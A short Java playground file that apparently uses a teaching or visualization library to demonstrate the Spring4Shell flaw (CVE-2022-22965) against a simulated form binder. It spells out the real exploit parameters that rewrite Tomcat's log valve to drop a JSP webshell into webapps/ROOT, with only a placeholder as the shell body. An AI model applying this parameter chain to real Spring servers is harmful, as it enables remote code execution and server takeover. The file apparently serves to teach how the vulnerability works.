import visual.VisualPropertyBinding;
import visual.VisualPropertyBinding.Target;

public class Playground {
    public static void main(String[] args) {
        // Spring4Shell, CVE-2022-22965: Spring 5.3.17, JDK 11, a WAR on Tomcat,
        // and any controller that binds a POJO with @ModelAttribute.
        // The form binds onto a DTO -- it makes no difference, because every
        // object has getClass().
        VisualPropertyBinding api = VisualPropertyBinding.naive();
        api.bindTo(Target.DTO);

        String valve = "class.module.classLoader.resources.context.parent.pipeline.first.";
        api.postForm(
                valve + "pattern", "<% webshell %>",
                valve + "suffix", ".jsp",
                valve + "directory", "webapps/ROOT",
                valve + "prefix", "shell",
                valve + "fileDateFormat", "");
        api.report();
    }
}
